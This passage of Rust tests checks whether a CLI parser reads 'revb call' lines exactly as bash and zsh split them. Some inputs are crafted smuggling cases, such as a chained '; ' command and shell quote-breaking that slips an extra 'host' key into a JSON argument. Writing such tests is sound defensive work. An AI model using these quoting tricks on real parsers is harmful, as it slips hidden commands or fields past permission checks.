            "'{\"tab\":2}' '{\"tab\":3}'",
            "'{\"tab\":2}' --all",
            "'{\"tab\":2}{}'",
            "tab=2",
            "'[2]'",
            "2",
            "''",
        ] {
            let command = format!("revb call list_endpoints {argument}");
            assert!(!is_own_cli(&command), "{command}");
            assert!(!is_own_cli(&format!("revb list; {command}")), "{command}");
        }
        assert!(!is_own_cli("revb call"));
    }

    #[test]
    fn a_call_is_read_as_bash_and_zsh_hand_it_over() {
        for argument in [
            "'{\"text\":\"it'\\''s\"}'",
            "'{\"tab\":2,\"a\":\"'\\\",\\\"host\\\":\\\"bank'\"}'",
            "\"{\\\"a\\\":\\\"b \\\\\\\\ c\\\"}\"",
            "'{\"a\":'\"\\\"b\\\"\"\\}",
            "\\{\\\"a\\\":1,\\\"a\\\":2\\}",
            "\\\n  '{\"a\"'\\\n':\"b\\n\"}'",
            "{}",
            "''{}\"\"",
        ] {
            let line = format!("revb call find\"ing\"_\\add {argument}");
            let calls = own_cli_calls(&line);
            let (tool, args) = calls.first().unwrap_or_else(|| panic!("{line}"));
            for (shell, no_rc) in [("/bin/bash", "--norc"), ("/bin/zsh", "-f")] {
                if !std::path::Path::new(shell).exists() {
                    continue;
                }
                let script = format!("revb() {{ printf '%s\\0' \"$@\"; }}\n{line}");
                let out = std::process::Command::new(shell)
                    .args([no_rc, "-c", &script])
                    .output()
                    .unwrap();
                let out = String::from_utf8(out.stdout).unwrap();
                let words: Vec<&str> = out.split_terminator('\0').collect();
                let [call, name, json] = words[..] else {
                    panic!("{shell}: {line}: {words:?}");
                };
                assert_eq!((call, name), ("call", tool.as_str()), "{shell}: {line}");
                let got: Value = serde_json::from_str(json).unwrap();
                assert_eq!(args.as_ref(), Some(&got), "{shell}: {line}");
            }
        }
    }
}
